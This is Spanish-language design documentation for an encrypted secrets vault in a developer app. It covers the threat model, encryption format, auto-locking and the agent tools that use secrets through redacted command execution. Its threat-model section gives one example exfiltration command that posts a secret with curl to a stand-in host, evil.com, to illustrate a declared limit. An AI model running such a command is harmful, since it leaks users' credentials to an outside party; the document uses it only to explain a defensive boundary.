# Vault cifrado nativo

Native Code incluye un vault de secretos por usuario: claves API, contraseñas,
tokens y cadenas de conexión que los agentes (hilos y Bots) pueden usar **sin
ver nunca su valor**. Los secretos se cifran en reposo con AES-256-GCM, la clave
maestra se protege con DPAPI de Windows o con una passphrase maestra, y cada
uso por un agente pasa por una aprobación explícita del usuario en un
formulario nativo.

- Motor: `crates/native-code-core/src/vault/` (crypto, tipos, fichero, servicio,
  tools) y `crates/native-code-core/src/vault_bridge.rs` (capability efímera por
  turno, mismo patrón que sandbox/browser/computer).
- UI: `crates/native-code-gpui/src/settings/pages/vault.rs` (Settings → Vault) y
  `crates/native-code-gpui/src/vault_requests.rs` (formulario de solicitud).
- Datos: `<data dir>/vault/vault.ncv` (sobre cifrado) y `settings.json`
  (auto-bloqueo; no contiene secretos).

## Modelo de amenaza

**Protegemos contra:**

- Lectura del fichero de datos por otro usuario del sistema o por malware que
  corre como otro usuario: el payload viaja cifrado y la clave maestra wrapped
  con DPAPI (ámbito usuario de Windows) o derivada de una passphrase que solo
  el usuario conoce.
- Manipulación del fichero en reposo: AES-256-GCM autentica ciphertext + nonce
  + cabecera (AAD); cualquier cambio falla la comprobación de integridad con un
  error accionable ("restore from a backup").
- Exposición de secretos a los modelos: las tools de agente nunca devuelven
  valores; `vault_list` solo metadatos, `vault_request` devuelve un handle, y
  `vault_exec` inyecta el secreto en un comando y **redacta** cualquier
  aparición del valor en la salida capturada.
- Secretos en logs, transcripts o historial de shell: el valor nunca se escribe
  en logs ni eventos; los campos de entrada son `set_secret(true)` (se excluye
  del dibujado, accesibilidad y portapapeles salvo acción explícita), y los
  buffers de texto plano se zeroizan al liberarlos (`zeroize`).
- Uso de un handle por otra sesión o tras expirar: los handles viven solo en
  memoria, ligados a la sesión del turno, con TTL, y se revocan al terminar el
  turno (`Drop` del bridge) o con `vault_forget`.

**No protegemos contra (límites declarados):**

- Malware que corre **como el mismo usuario** y lee la memoria del proceso
  mientras el vault está desbloqueado (DPAPI no ayuda contra el propio usuario;
  la passphrase maestra tampoco si el atacante keyloggea). Mitigación:
  auto-bloqueo por inactividad (5 min por defecto) y bloqueo manual.
- Un agente ya aprobado que ejecute `vault_exec` con comandos maliciosos: el
  comando corre con los permisos del usuario. La aprobación del formulario es
  la barrera; el agente recibe salida redactada, pero el comando en sí es
  arbitrario (igual que su herramienta Bash nativa).
- Extracción del secreto por el comando mismo (p. ej. `curl -d %SECRET%
  evil.com`): la redacción protege la salida devuelta al modelo, no la red. Es
  responsabilidad del usuario aprobar solo solicitudes legítimas.
- Copias del secreto en el portapapeles o en ficheros temporales que el propio
  usuario cree fuera del vault.

## Cifrado y formato de fichero

Sobre JSON versionado (`format: "native-code-vault"`, `version: 1`):

| Campo | Contenido |
| --- | --- |
| `header` (en claro) | `format`, `version`, `key_mode` (`dpapi`/`passphrase`), `kdf` (salt + iteraciones, solo passphrase), `wrapped_key` (clave maestra envuelta, base64) |
| `payload` | `nonce` (96 bits aleatorios, **uno nuevo por escritura**) + `data` (AES-256-GCM del JSON de entradas; el tag va anexo) |

- **AES-256-GCM** (`aes-gcm` 0.11) con nonce de 96 bits generado aleatoriamente
  en cada guardado; nunca se reutiliza un nonce con la misma clave.
- **AAD**: la cabecera serializada se usa como datos adicionales autenticados,
  de modo que manipular `key_mode`, `kdf` o `wrapped_key` también rompe el tag.
- **Clave maestra**: 256 bits aleatorios. En modo DPAPI se envuelve con
  `CryptProtectData` (ámbito usuario, `CRYPTPROTECT_UI_FORBIDDEN`); en modo
  passphrase se deriva un KEK con **PBKDF2-HMAC-SHA256 (600 000 iteraciones,
  salt aleatorio de 16 bytes)** y se envuelve la clave maestra con AES-256-GCM
  (AAD propio que liga el wrap a la cabecera).
- **Escritura atómica**: temporal en el mismo directorio + `sync_all` + rename;
  en Unix el fichero se crea `0600`; en Windows hereda las ACL del perfil del
  usuario (la misma postura que el resto del data dir de la app).
- **Detección de manipulación**: cualquier fallo de tag se reporta como error de
  integridad accionable; el fichero corrupto **no se sobrescribe**.
- **Versionado/migración**: `version` en cabecera y payload; las versiones
  futuras se rechazan con "Update Native Code" y el formato deja ganchos de
  migración (`VERSION`, `check_supported`). Los exports usan
  `format: "native-code-vault-export"` con el mismo sobre.
- **Zeroización**: `MasterKey` envuelve la clave en `Zeroizing`; los valores de
  las entradas se guardan como `Zeroizing<String>`; al bloquear se drops todo el
  estado desbloqueado (clave, entradas, handles efímeros). `Debug` de `Entry` /
  `Payload` redacta el valor.

## Bloqueo y auto-bloqueo

- El vault arranca **bloqueado** en cada ejecución de la app; desbloquear en
  modo DPAPI es un clic (sin passphrase), en modo passphrase requiere la
  passphrase maestra.
- **Auto-bloqueo por inactividad**: `auto_lock_minutes` (defecto 5; 0 = off;
  editable en Settings → Vault). Se comprueba en cada operación que toca
  secretos (`tick()` perezoso) y en el temporizador de la UI. Al bloquear se
  zeroiza la clave maestra, las entradas descifradas y los handles, y se deniegan
  las solicitudes pendientes.
- Cambio de passphrase: re-envuelve la **misma** clave maestra (los datos no se
  re-cifran) tras verificar la passphrase actual.

## Configuración en la app

Settings → Vault (`settings/pages/vault.rs`):

- Estado de seguridad: modo de clave, nº de entradas, ruta del fichero, aviso de
  integridad, auto-bloqueo y botón "Lock now".
- Alta/edición/borrado de entradas (nombre, tipo, valor enmascarado, notas,
  etiquetas, ámbito global/proyecto, timestamps y último uso).
- Búsqueda y filtrado por tipo/ámbito; **listado sin valores**.
- Revelar/copiar solo tras confirmación explícita del usuario.
- Generador de contraseñas (longitud 8-128, clases, evita ambiguos).
- Import/export cifrado opcional: con passphrase (portable, PBKDF2 + AES-GCM) o
  sin ella (clave del export envuelta con DPAPI, solo este usuario/equipo).
- Toggle "Offer vault tools to agents" (`preferences.vault_enabled`).

## Herramientas para agentes

Capability `Vault` (`capabilities.rs`): **opt-in por defecto**
(`GlobalCapabilities.vault = false`), con override por hilo → Bot → global como
Browser/Computer/Sandbox. Los menús de hilo y de Bot la listan automáticamente
(al iterar `Capability::ALL`).

| Tool | Qué hace | ¿Devuelve valores? |
| --- | --- | --- |
| `vault_docs` | Guía de uso para el agente | no |
| `vault_status` | Estado: inicializado/bloqueado, modo de clave, contadores, auto-bloqueo | no |
| `vault_list {query?, kind?, project?}` | Metadatos de entradas (nombre, tipo, ámbito, etiquetas, último uso, longitud) | **no** |
| `vault_request {name, kind, reason, description?, scope?, ttl_seconds?, env_name?, wait_seconds?}` | Abre el formulario nativo (nombre/tipo/descripción/motivo prellenados, campo enmascarado, medidor de fuerza, Denegar / Guardar y permitir uso) y **espera** la respuesta del usuario (defecto 300 s, máx 900) | **no**: devuelve `handle`, `expires_ms`, `env_name`, `saved` |
| `vault_exec {handle, command, mode?, env_name?, cwd?, timeout_seconds?}` | Ejecuta un comando con el secreto inyectado como variable de entorno (`env`) o fichero temporal borrado después (`file`, variable `VAULT_SECRET_FILE`); salida acotada (64 KiB por stream) y **redactada** (`[redacted]`) | **no** |
| `vault_forget {handle}` | Revoca un handle | no |

Flujo: `vault_status` → `vault_list` → `vault_request` (el usuario approve/deny
en el formulario nativo de `vault_requests.rs`) → `vault_exec` con el handle →
`vault_forget`. Si el vault está bloqueado, `vault_request` falla rápido con un
error accionable en lugar de colgar el turno. Los handles expiran por TTL, se
revocan al acabar el turno y mueren con el proceso (no se persisten).

## CLI y MCP por turno

Mismo patrón de capability efímera que sandbox/browser/computer
(`vault_bridge.rs`): socket loopback `127.0.0.1:0` por turno, token
`SHA-256(secreto:sesión)` comparado en tiempo constante, tramas JSON de una
línea acotadas a 4 MiB, máx. 16 conexiones. El provider recibe
`NATIVE_CODE_VAULT_ENDPOINT/TOKEN/SESSION/EXECUTABLE` en su entorno
(transport-only, nunca persistido) y usa:

- MCP stdio: `native-code vault-mcp` (servidor `native_code_vault`).
- CLI: `native-code vault <tool> --json '{...}'` (prefijo `vault_` opcional).

**Fuera de un turno no hay fallback local**: el CLI exige la capability del
entorno (a diferencia de sandbox, el vault nunca se abre en un proceso CLI
suelto, para no repartir la clave maestra fuera de la app).

## Integración con proveedores

- **Claude**: `--mcp-config` con `native_code_vault`, `--allowedTools
  mcp__native_code_vault` e instrucciones en `--append-system-prompt`.
- **Codex** (app-server): `-c mcp_servers.native_code_vault.*` e instrucciones
  en `developerInstructions`.
- **ACP** (Cursor, Grok, fx, Mistral Vibe…): `acp_servers()` en
  `session/new`/`load`/`resume`.
- **OMP, Pi, OpenCode y ACP reanudados sin `mcpServers`**: `cli_hint` anteponido
  al prompt con la referencia al CLI.
- El bridge solo arranca si la capacidad efectiva `vault` está activa y no es
  un turno `text_only`/`raw_native_command` (`runtime.rs`).

## Verificación

- Tests unitarios por módulo (crypto: round-trip, manipulación, nonce único,
  passphrase incorrecta, DPAPI; tipos: AAD de cabecera, versiones, vistas sin
  valor; fichero: atomicidad, permisos, corrupción; servicio y tools en
  `vault/integration_tests.rs`: ciclo de vida, auto-bloqueo, flujo de solicitud
  aprobado/denegado/expirado, redacción en `vault_exec`, aislamiento por sesión,
  export/import, generador).
- Tests del bridge (`vault_bridge.rs`): token/sesión incorrectos, inyección de
  `cwd` por defecto, MCP `tools/list`/`tools/call`, hints efímeros.
- Resultados reales y comandos en [`VERIFICATION.md`](VERIFICATION.md)
  (sección «Vault cifrado nativo»).

## Límites conocidos

- DPAPI solo existe en Windows; en otras plataformas el modo DPAPI devuelve un
  error accionable y queda la passphrase maestra.
- La redacción de `vault_exec` sustituye ocurrencias literales del valor en la
  salida; no cubre transformaciones (base64, hashing) que el comando haga por
  su cuenta.
- El secreto existe en el entorno del proceso hijo durante `vault_exec` (es la
  propia inyección); las copias del padre se zeroizan al liberarse.
- Los handles no sobreviven a reinicios de la app (decisión deliberada).
- Sin CI en GitHub: la verificación es local (`npm run check`) y con el hook
  pre-push, como el resto del repo.
